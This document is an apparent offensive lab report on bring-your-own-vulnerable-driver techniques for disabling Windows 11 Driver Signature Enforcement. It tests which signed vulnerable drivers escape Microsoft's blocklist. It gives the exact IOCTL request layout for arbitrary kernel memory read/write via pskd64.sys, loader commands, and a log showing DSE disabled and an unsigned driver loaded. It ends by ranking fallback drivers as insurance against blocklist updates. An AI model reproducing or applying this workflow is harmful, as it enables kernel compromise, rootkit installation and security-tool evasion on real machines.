# BYOVD pool for the DSE bypass - lab measurements (UMBRA-LAB, build 26300)

Question: `ufudev64.sys` (embedded in `DseLoader.exe`) is a well-known BYOVD
driver. Microsoft's vulnerable-driver blocklist can be updated by Windows
Update at any moment. What else can flip the DSE callback on a current
Windows 11 x64 box?

## Blocklist baseline (measured on the VM)

| Item | Value |
|---|---|
| `HKLM\SYSTEM\CurrentControlSet\Control\CI\Config\VulnerableDriverBlocklistEnable` | `1` (enforced) |
| `C:\Windows\System32\CodeIntegrity\driversipolicy.p7b` | 244 922 B, 2026-12-15, sha256 `9e1399a555018b711e40d0ef0dfb7286ebbd33e65f8c56f4f4640330a269d125` |
| Host policy copy (for comparison) | 242 130 B, 2025-10-17 |

The p7b stores the **authentihash SHA256** of each denied driver (verified: 560
of 2 417 samples from a public vulnerable-driver pool hit the host p7b by
authentihash, only 2 by file sha256). Checking a candidate = `bytes.fromhex(authentihash) in p7b`.

**ufudev64.sys (embedded in DseLoader.exe)** - sha256 `dc2f58dc…`, authentihash
`b702f065387d922b1851aaefd43f62d4af8318bf271edfc93298c6934d64d5bb`,
signed *Microsoft Windows Hardware Compatibility Publisher* (WHQL). **Not in the
VM p7b** - it still loads today. So the current loader works;
the hunt below is insurance.

## Shortlist from a public vulnerable-driver pool (595 entries, 1 078 samples)

Filter: authentihash not in the VM p7b, filename/description hinting at
memory / IO / hardware access. 17 samples downloaded from
copied to the
guest, `sc create zqN` + `sc start` + `sc stop` + `sc delete` in a loop
(log `cand_log.txt` in `C:\UmbraLab\km`).

| driver | device | loaded (blocklist on) | note |
|---|---|---|---|
| `pskd64.sys` (APSoft PCIScope 4.00.032) | `\\.\PSKD64` | **RUNNING** | **arbitrary kernel VA read/write**, see below |
| `sivx64.sys` (SIV v5.85) | `\\.\SIVDRIVER` | RUNNING | cmd 0x14 phys R/W via resolved `MmMapIoSpace`; MSR, port IO |
| `argusmonitor.sys` (2.40.2) | `\\.\ArgusMonitorCTLD` | RUNNING | 47 IOCTLs: phys R/W, port IO, PCI cfg, MSR |
| `tcio.sys` (Beckhoff TwinCAT 3) | `\Device\TCBADEV` etc. | RUNNING | phys R/W via `\Device\PhysicalMemory`, MMIO, PCI cfg |
| `asussaio.sys` (ASUS) | `\\.\AsusSAIO` | RUNNING | CVE-2024-55408 |
| `asio3_64.sys` (ASUS) | `\\.\Asusgio3` | RUNNING | port/phys (MmGetPhysicalAddress) |
| `lnvmsrio.sys` (Lenovo 3.1.0.29) | `\\.\WinMsrDev` | RUNNING | MSR R/W (CVE-2025-8061) |
| `msio64.sys` (MICSYS) | `\\.\MsIo` | RUNNING | CVE-2020-17382 - stack overflow, needs ROP/SMEP |
| `dpmemio.sys` (ET&T) | `\\.\dpMemIO` | RUNNING | 0xC80A2420 read / 0xC80A2424 write phys, port IO |
| `qiomem.sys` (Toshiba) | (none in strings) | RUNNING | TT IO & memory access; valium007 writeup |
| `hwrwdrv.sys` | `\\.\HwRwDrv` | RUNNING | "Hardware read & write driver" (ESET EDR-killers) |
| `pskmad.sys` (Panda) | `\\.\PSMEMDriver` | RUNNING | "Panda Kernel Memory Access Driver" |
| `directio64.sys` | `\\.\LoopLpt` etc. | RUNNING | DirectIO ports |
| `winmeminfo.sys` | (no device string) | RUNNING | `PsLookupProcessByProcessId`, `MmMapIoSpaceEx` |
| `iqvw64e.sys` (Intel 1.03.0.7, CVE-2015-2291) | `\\.\Nal` | **FAIL 0x800b010c** | `CERT_E_REVOKED` - VeriSign 2010 cert revoked, dead |
| `bs_def64.sys` (BIOSTAR) | - | **FAIL 0x800b010c** | revoked cert |
| `enetechio64.sys` (ENE) | - | **FAIL 0x800b010c** | revoked cert |
| `hw.sys` (Marvin) | - | **FAIL 0x800b010c** | revoked cert |

Key result: **not on the blocklist is not enough** - the old classics
(`iqvw64e.sys`, `bs_def64.sys`, `enetechio64.sys`, `hw.sys`) pass the hash
check but die at load with `0x800b010c` (certificate revoked, `sc start` error
`2148204812`). The blocklist status must be checked *and* the cert chain must
be alive - the VM `sc start` is the arbiter.

## PSKD64.SYS - the replacement (measured end-to-end)

`APSoft PCIScope` 4.00.032, EV-signed (SSL.com EV Code Signing Intermediate CA
R3), 466 336 B, md5 `741daa162541343e15f0448487ca52c5`. It is publicly listed
(issue #408) and **not in the VM blocklist**; it loads with
`VulnerableDriverBlocklistEnable=1`.

Device `\\.\PSKD64`. One IOCTL `0x220044` with a 0xC0-byte request header plus
data at +0xC0:

| off | field | value |
|---|---|---|
| +0x00 | opcode | `1` |
| +0x2C | sub-opcode | `0x701E` read, `0x701F` write |
| +0x34 | total request size | `0xC0 + size` |
| +0x94 | address space | `1` = memory |
| +0x95 | granularity | `8` (QWORD; 1/2/4/8 accepted) |
| +0x9C | physical address | `0` in VA mode |
| +0xA4 | virtual address | target kernel VA |
| +0xAC | length | bytes |
| +0xC0 | data | in for write, out for read |

Implementation: `km/pskd_backend.hpp` (`PskdOpenDevice/PskdRead64/PskdWrite64/PskdXfer`),
client `km/dseloader/MainPskd.cpp` (`DseLoaderP.exe`, built by
`build_dseloaderp.ps1`), reusing `DseTool.hpp` unchanged via
`#define CorRead64 PskdRead64` etc. `DseLoaderP.exe` does **not** embed the
driver - the path is an argument:

```powershell
DseLoaderP.exe C:\UmbraLab\km\cand\pskd64.sys --svc wincache_km
DseLoaderP.exe C:\UmbraLab\km\cand\pskd64.sys C:\path\driver.sys [filesys]
```

### Measurement (VM 26300, `testsigning No`, blocklist on)

```
CREATE: [SC] CreateService EXITO
[*] installing PSKD64 service: p19DC3BB622
> sc create p19DC3BB622 type= kernel binPath= "\??\C:\UmbraLab\km\cand\pskd64.sys"
> sc start p19DC3BB622
[+] PSKD64 started
[+] PSKD64 device opened
[*] disabling DSE
[+] kernel base: 0xFFFFF800D5C00000
[*] using local PDB cache
[+] SeCiCallbacks: 0xF051A0 ZwFlushInstructionCache: 0x6B7390
[+] DSE disabled
> sc start wincache_km
[+] service wincache_km started          -> STATE 4 RUNNING (test-signed .sys)
[*] restoring DSE
[+] DSE restored
> sc stop p19DC3BB622 ; sc delete p19DC3BB622
[+] done   EXITCODE=0
```

DSE restore verified: after `sc delete wincache_km`, re-creating the service
and `sc start` -> **error 577**. Blocklist-on + PSKD64 + test-signed driver
loaded = the same end state as the ufudev64 flow.

## Recommendation

- Primary: `ufudev64.sys` (WHQL, not listed, works today).
- Fallback: `PSKD64.SYS` (`DseLoaderP.exe`) - verified with the blocklist on,
  EV cert valid.
- Reserve pool (loaded, primitive documented, not yet wired into a loader):
  `sivx64.sys`, `argusmonitor.sys`, `tcio.sys`, `dpmemio.sys`, `hwrwdrv.sys`,
  `pskmad.sys`. All phys-memory/port-IO class; they need a VA->PA step for a
  kernel-VA patch (or write through `\Device\PhysicalMemory` after translating).
- Dead: `iqvw64e.sys` and the other 3 revoked-cert drivers.
